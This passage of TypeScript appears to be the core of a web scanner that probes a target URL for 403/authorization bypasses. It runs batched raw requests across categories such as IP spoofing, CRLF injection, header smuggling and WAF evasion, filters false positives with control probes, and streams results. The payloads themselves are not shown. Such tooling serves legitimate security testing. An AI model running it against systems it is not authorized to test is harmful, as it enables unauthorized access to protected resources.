                        .filter(test => !allowedCategories || allowedCategories.has(test.category.toLowerCase()))
                        .sort((a, b) => a.priority - b.priority);

                    if (selectedTests.length === 0) {
                        send('error', { error: 'No tests selected. Check the mode/category filter.' });
                        controller.close();
                        return;
                    }

                    send('progress', {
                        phase: 'scanning',
                        message: `Testing ${selectedTests.length} payloads (${mode} mode, ${new Set(selectedTests.map(test => test.category)).size} categories)...`,
                        tested: 0,
                        total: selectedTests.length,
                        found: 0,
                    });

                    // ── EXECUTE ──
                    const concurrencyLimit = Math.max(1, Math.min(Number(concurrency) || 24, 40));
                    const perRequestTimeout = Math.max(1000, Math.min(Number(timeoutMs) || 5000, 10000));
                    const overallDeadline = Date.now() + Math.max(10000, Math.min(Number(deadlineMs) || 45000, 55000));

                    const results: BypassResult[] = [];
                    const dedupMap = new Map<string, BypassResult>();
                    const scanStartedAt = Date.now();
                    let tested = 0;
                    let requestsSent = 0;
                    let deduped = 0;
                    let timedOut = false;
                    let controlProbes = 0;
                    let falsePositivesFiltered = 0;
                    const controlCache = new Map<string, RawResponse | null>();
                    const controlPath = `/authunt-control-${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 8)}`;

                    const context: EvaluationContext = {
                        baseline,
                        homepage,
                        notFound,
                        authPage,
                        targetUrl: targetUrlString,
                        origStatus: originalStatusResolved,
                        request: (url, options = {}) => rawHTTPRequest(url, { timeoutMs: perRequestTimeout, ...options }),
                    };

                    // Technique shape without path-specific values: all path
                    // variants share one control probe, and all header values
                    // of the same header share one, so calibration stays cheap.
                    const controlKeyFor = (test: TestCase) => [
                        test.method,
                        Object.keys(test.headers || {}).sort().join(','),
                        (test.rawHeaders || []).map(([key]) => key).sort().join(','),
                        test.httpVersion || '1.1',
                        test.omitHost ? 'no-host' : 'host',
                        test.chunked ? 'chunked' : '',
                        test.absoluteForm ? 'absolute' : '',
                        test.pathOverride !== undefined ? 'path' : 'url',
                    ].join('|');

                    for (let i = 0; i < selectedTests.length; i += concurrencyLimit) {
                        if (Date.now() >= overallDeadline) {
                            timedOut = true;
                            break;
                        }

                        const batch = selectedTests.slice(i, i + concurrencyLimit);
                        const batchResults = await Promise.allSettled(
                            batch.map(async (test) => {
                                requestsSent++;
                                const response = await context.request(test.url, {
                                    method: test.method,
                                    headers: test.headers,
                                    rawHeaders: test.rawHeaders,
                                    body: test.body,
                                    pathOverride: test.pathOverride,
                                    httpVersion: test.httpVersion,
                                    omitHost: test.omitHost,
                                    chunked: test.chunked,
                                    absoluteForm: test.absoluteForm,
                                    timeoutMs: perRequestTimeout,
                                });

                                if (!response) return null;

                                const evaluation = await evaluateResponse(response, test, context);
                                if (!evaluation) return null;

                                // Calibrate against a random path using the same
                                // technique. If the random path returns the same
                                // page, the "bypass" is just a catch-all response.
                                const needsControl = evaluation.success ||
                                    (evaluation.kind === 'partial' && response.status >= 200 && response.status < 300);

                                if (needsControl && controlProbes < 120) {
                                    const controlKey = controlKeyFor(test);
                                    if (!controlCache.has(controlKey)) {
                                        const controlTest = buildControlTest(test, cleanPath, controlPath);
                                        const controlResponse = await context.request(controlTest.url, {
                                            method: controlTest.method,
                                            headers: controlTest.headers,
                                            rawHeaders: controlTest.rawHeaders,
                                            body: controlTest.body,
                                            pathOverride: controlTest.pathOverride,
                                            httpVersion: controlTest.httpVersion,
                                            omitHost: controlTest.omitHost,
                                            chunked: controlTest.chunked,
                                            absoluteForm: controlTest.absoluteForm,
                                            timeoutMs: perRequestTimeout,
                                        });
                                        controlCache.set(controlKey, controlResponse);
                                        controlProbes++;
                                        requestsSent++;
                                    }

                                    const controlResponse = controlCache.get(controlKey) ?? null;
                                    if (controlResponse && isCatchAll(response, controlResponse)) {
                                        falsePositivesFiltered++;
                                        return null;
                                    }
                                }

                                const result: BypassResult = {
                                    technique: test.technique,
                                    category: test.category,
                                    url: test.pathOverride !== undefined
                                        ? `${origin}${test.pathOverride}`
                                        : test.url,
                                    statusCode: response.status,
                                    contentLength: response.body.length,
                                    success: evaluation.success,
                                    kind: evaluation.kind,
                                    evidence: evaluation.evidence,
                                    headers: Object.keys(test.headers).length > 0 ? test.headers : undefined,
                                    responseTime: response.time,
                                    isWaf: evaluation.isWaf,
                                    confidence: evaluation.confidence,
                                    title: evaluation.title || undefined,
                                    method: test.method,
                                    httpVersion: test.httpVersion,
                                    bodyHash: quickHash(response.body),
                                };

                                return result;
                            }),
                        );

                        for (const settled of batchResults) {
                            if (settled.status !== 'fulfilled' || !settled.value) continue;

                            const result = settled.value;
                            const dedupKey = [
                                result.statusCode,
                                Math.round(result.contentLength / 64),
                                result.bodyHash || '',
                                result.evidence.includes('→') ? result.evidence.split('→').pop()?.trim() : '',
                            ].join('|');

                            const existing = dedupMap.get(dedupKey);
                            if (existing) {
                                existing.alsoVia = [...(existing.alsoVia || []), result.technique].slice(0, 24);
                                deduped++;
                                send('result_update', existing);
                                continue;
                            }

                            dedupMap.set(dedupKey, result);
                            results.push(result);
                            send('result', result);
                        }

                        tested += batch.length;
                        const currentCategory = batch[0]?.category || 'Unknown';
                        send('progress', {
                            phase: 'scanning',
                            message: `Testing: ${currentCategory}`,
                            tested,
                            total: selectedTests.length,
                            found: results.length,
                            successCount: results.filter(result => result.success).length,
                        });
                    }

                    const confidenceOrder: Record<Confidence, number> = { high: 0, medium: 1, low: 2 };
                    results.sort((a, b) => {
                        if (a.success !== b.success) return a.success ? -1 : 1;
                        if (confidenceOrder[a.confidence] !== confidenceOrder[b.confidence]) {
                            return confidenceOrder[a.confidence] - confidenceOrder[b.confidence];
                        }
                        return a.statusCode - b.statusCode;
                    });

                    const categoryCounts: Record<string, number> = {};
                    for (const test of selectedTests) {
                        categoryCounts[test.category] = (categoryCounts[test.category] || 0) + 1;
                    }

                    const byCategory = (names: string[]) =>
                        names.reduce((total, name) => total + (categoryCounts[name] || 0), 0);

                    send('complete', {
                        results,
                        stats: {
                            totalTested: timedOut ? tested : selectedTests.length,
                            planned: selectedTests.length,
                            successCount: results.filter(result => result.success).length,
                            partialCount: results.filter(result => !result.success).length,
                            highConfidence: results.filter(result => result.success && result.confidence === 'high').length,
                            mediumConfidence: results.filter(result => result.success && result.confidence === 'medium').length,
                            lowConfidence: results.filter(result => result.success && result.confidence === 'low').length,
                            originalStatus: originalStatusResolved,
                            targetPath: cleanPath,
                            baselineTitle: baseline.title,
                            homepageFiltered: !!homepage,
                            notFoundFiltered: !!notFound,
                            authPageFiltered: !!authPage,
                            mode,
                            concurrency: concurrencyLimit,
                            perRequestTimeout,
                            elapsedMs: Date.now() - scanStartedAt,
                            timedOut,
                            requestsSent,
                            deduped,
                            controlProbes,
                            falsePositivesFiltered,
                            byCategory: categoryCounts,
                            categories: {
                                headerInjection: byCategory([
                                    'IP Spoofing', 'Host Override', 'URL Override', 'Header Spoofing', 'Multi-Header Combo',
                                    'Header Duplication', 'Absolute URI',
                                ]),
                                pathManipulation: byCategory([
                                    'Path Manipulation', 'Unicode Normalization', 'Semicolon Injection', 'Sub-path Fuzzing',
                                    'Deep Encoding', 'CRLF Injection', 'API Versioning', 'Mid-path Injection',
                                    'Case Flipping', 'Bug Bounty Tips',
                                ]),
                                httpMethods: byCategory(['HTTP Method', 'Method Override', 'Protocol']),
                                userAgents: byCategory(['User-Agent']),
                                protocolDowngrade: byCategory(['Protocol Override', 'WAF Evasion', 'Content Negotiation', 'Cache Busting', 'Range Abuse', 'Header Smuggling']),
                            },
                        },
                    });
                } catch (error) {
                    send('error', { error: error instanceof Error ? error.message : 'Scan failed' });
                } finally {
                    controller.close();
                }
            },
        });

        return new Response(stream, {
            headers: {
                ...corsHeaders,
                'Content-Type': 'text/event-stream',
                'Cache-Control': 'no-cache',
                'Connection': 'keep-alive',
            },
        });

    } catch (error) {
        return new Response(
            JSON.stringify({ error: error instanceof Error ? error.message : 'failed' }),
            { status: 500, headers: { ...corsHeaders, 'Content-Type': 'application/json' } },
        );
    }
};
